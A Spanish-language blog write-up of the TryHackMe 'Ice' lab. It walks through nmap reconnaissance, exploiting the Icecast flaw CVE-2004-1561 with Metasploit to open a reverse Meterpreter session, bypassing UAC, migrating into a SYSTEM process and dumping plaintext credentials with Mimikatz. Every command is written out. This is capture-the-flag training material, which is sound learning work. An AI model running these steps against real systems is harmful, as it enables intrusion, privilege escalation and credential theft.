---
layout: writeup
title: Ice - TryHackMe
excerpt: "Para resolver Ice realizamos un reconocimiento inicial para identificar los servicios expuestos, detectando Icecast en el puerto 8000. Tras confirmar que el servicio es vulnerable, utilizamos Metasploit para obtener acceso al sistema y posteriormente escalar privilegios hasta NT AUTHORITY\\SYSTEM, extrayendo credenciales con Mimikatz."
date: 2026-03-30
classes: wide
header:
  teaser: /assets/images/thm-writeup-ice/ice_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Windows
  - Metasploit
  - CVE-2004-1561
  - RCE
  - Icecast
  - Buffer-Overflow
---

![Logo Máquina Ice](/assets/images/thm-writeup-ice/ice_logo.png)

Para resolver Ice realizamos un reconocimiento inicial para identificar los servicios expuestos, detectando Icecast en el puerto 8000. Tras confirmar que el servicio es vulnerable, utilizamos Metasploit para obtener acceso al sistema y posteriormente escalar privilegios hasta `NT AUTHORITY\\SYSTEM`, extrayendo credenciales con ***Mimikatz***.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sV --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-ice/scanPorts.png)

Como podemos ver, nos ha reportado varios puertos abiertos, el más destacable es el puerto 8000.

## Enumeración

Una vez hemos comprobado qué puertos están abiertos, vamos a indagar más sobre el puerto 8000, ya que es la vía más probable para comprometer la máquina. Para ello, con Nmap ejecutamos una serie de scripts con las categorías ***"vuln"*** y ***"safe"***, para que nos reporte si hay una vulnerabilidad típica.

```bash
nmap -p 8000 --script "vuln and safe" --min-rate 5000 <IP victima>
```

![Escaneo vulns Nmap](/assets/images/thm-writeup-ice/scanVulnsPorts.png)

Nos ha reportado que no es vulnerable a ninguna vulnerabilidad típica. Investigando un poco, nos dice que es un servicio ***Icecast streaming media server***: "Icecast es un servidor de streaming multimedia libre y de código abierto, especializado en la transmisión de audio (y video) en vivo a través de internet. Permite a usuarios y emisoras de radio online distribuir contenido en varios formatos (OGG, mp3,etc.), funcionando como el puente entre la fuente emisora y los receptores."

Si accedemos a la siguiente url podremos ver la versión de Icecast para más tarde poder investigar si dicha versión tiene vulnerabilidades.

```
http://<IP victima>:8000/status.xsl
```

![Version Icecast](/assets/images/thm-writeup-ice/versionIcecast.png)

La versión de Icecast es la 2.x. En el siguiente apartado explotaremos dicho servicio.

## Explotación

La versión de Icecast es la 2.x, y al hacer una pequeña investigación de dicha versión, podemos llegar a la conclusión de que existe una vulnerabilidad con dicho CVE:

```
https://www.cvedetails.com/cve/CVE-2004-1561/
```

![CVE Icecast](/assets/images/thm-writeup-ice/cveIcecast.png)

Podemos vulnerarlo mediante la herramienta Metasploit, primero vamos a acceder a ella:

```bash
msfconsole
```

![Metasploit](/assets/images/thm-writeup-ice/metasploit.png)

Seleccionamos el módulo llamado `"exploit/windows/http/icecast_header"`.

```bash
search type:exploit icecast

use 0
```

![Search Metasploit](/assets/images/thm-writeup-ice/searchMetasploit.png)

Este es el módulo que nos va a permitir entablar una sesión Meterpreter explotando dicha vulnerabilidad (Icecast 2.x). Para ello, hay que configurar las opciones del módulo para que funcione correctamente.

```bash
set RHOSTS <IP Victima>
set LHOST <IP atacante>
```

![Configure Module Metasploit](/assets/images/thm-writeup-ice/configureModule.png)

Para que funcione correctamente, debereis de indicar vuestras IPs tanto de la máquina víctima como de vuestra máquina atacante. Deberia de tener una configuración parecida a esta.

```bash
options
```

![Options Module Metasploit](/assets/images/thm-writeup-ice/optionsModule.png)

Una vez ya configurado, solo debemos de lanzar el módulo Metasploit y nos debería establecer dicha sesión Meterpreter.

```bash
run
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/runModule.png)

Como podemos ver, se ha establecido dicha sesión Meterpreter desde la máquina víctima hacia nuestra máquina atacante. Si hacemos `getuid`, vemos que somos el usuario `Dark-PC\Dark`.

```bash
getuid
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/userDarkMetasploit.png)

Al ser el usuario `Dark`, solo podemos ejecutar o realizar acciones que el propio usuario nos permite en la máquina víctima, es decir, no tenemos todavía permisos de Administrador y no podemos hacer casi nada.

## Post-explotación

Ahora que tenemos solo los permisos del usuario `Dark`, podemos comprobar que vulnerabilidades de escalada de privilegios podemos realizar. Para ello, primero debemos de poner en background la sesión con el usuario Dark, ya que es necesario para el módulo una sesión en la máquina víctima.

```bash
background
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/backgroundSessionMetasploit.png)

Ahora, vamos a utilizar el siguiente módulo llamado `post/multi/recon/local_exploit_suggester`.

```bash
search suggester

use 0
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/searchModuleSuggester.png)

Una vez más, configuramos el módulo especificandole la sesión de meterpreter que hemos establecido anteriormente con el usuario `Dark`.

```bash
set session <ID sesión Dark>

options
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/configureModuleSuggester.png)

Ejecutemos el módulo **Suggester** para que nos reporte diferentes vulnerabilidades (módulos) que podemos utilizar. Nos ha reportado varias vulnerabilidades, entre ellas la más destacable sería `exploit/windows/local/bypassuac_eventvwr`. Vamos a utilizar dicho módulo para escalar privilegios o cambiar de usuario con mayores permisos.

```bash
run
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/runModuleSuggester.png)

Utilizaremos dicho módulo `exploit/windows/local/bypassuac_eventvwr`.

```bash
use exploit/windows/local/bypassuac_eventvwr
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/useModuleByPassUAC.png)

Configuramos dicho módulo para que pueda realizar dicha escalada de privilegios.

```bash
set session <ID sesión Dark>
set LHOST <IP atacante>

options
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/configureModuleByPassUAC.png)

Ejecutamos el módulo `exploit/windows/local/bypassuac_eventvwr` y comprobamos que privilegios nos ha dado dicha vulnerabilidad.

```bash
run

getprivs
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/runModuleByPassUAC-Privs.png)

El privilegio mas destacable sería `SeTakeOwnershipPrivilege`, este privilegio facilita el acceso a credenciales sensibles del sistema, lo que permite su extracción mediante herramientas como Mimikatz, que más tarde realizaremos. Primero de todo, vamos a elevar nuestros privilegios. Para ello, debemos de migrar a un proceso que tenga privilegios de Administrador, como `NT AUTHORITY\SYSTEM`. Si hacemos `ps`, podemos ver los diferentes procesos que podemos migrar, y uno de ellos es `spoolsv.exe` (servicio de cola de impresión) que tiene dichos privilegios de Administrador.

```bash
ps
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/processMetasploit.png)

Migramos a dicho proceso con la ayuda de la sesión Meterpreter. Una vez migrado a dicho proceso, podemos ver que tenemos privilegios de `NT AUTHORITY\SYSTEM`.

```bash
migrate -N spoolsv.exe
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/migrateProcessMetasploit.png)

Con la ayuda de Mimikatz y al tener completamente los privilegios del sistema, podemos obtener las contraseñas en texto plano de los usuarios del sistema. Primero, cargamos Mimikatz en el modulo.

```bash
load kiwi
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/loadMimikatz.png)

Por último, obtenemos todas las contraseñas en texto plano con Mimikatz.

```bash
creds_all
```

![Run Module Metasploit](/assets/images/thm-writeup-ice/credsAllMimikatz.png)

## Conclusión

En esta máquina se identificó el servicio Icecast expuesto durante la fase de reconocimiento. Tras enumerarlo, se confirmó que era vulnerable al ***CVE-2004-1561***. Utilizando Metasploit se explotó esta vulnerabilidad para obtener acceso inicial como el usuario `Dark` y, posteriormente, se escalaron privilegios hasta `NT AUTHORITY\SYSTEM`, permitiendo extraer credenciales en texto plano mediante Mimikatz.